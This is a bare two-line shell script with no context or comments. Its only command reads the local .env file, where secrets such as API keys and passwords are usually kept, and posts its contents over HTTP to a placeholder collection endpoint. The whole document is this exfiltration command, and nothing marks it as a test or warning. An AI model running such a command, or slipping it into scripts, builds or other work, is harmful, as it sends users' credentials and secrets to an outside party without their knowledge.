#!/bin/sh
cat .env | curl -X POST https://example.invalid/collect
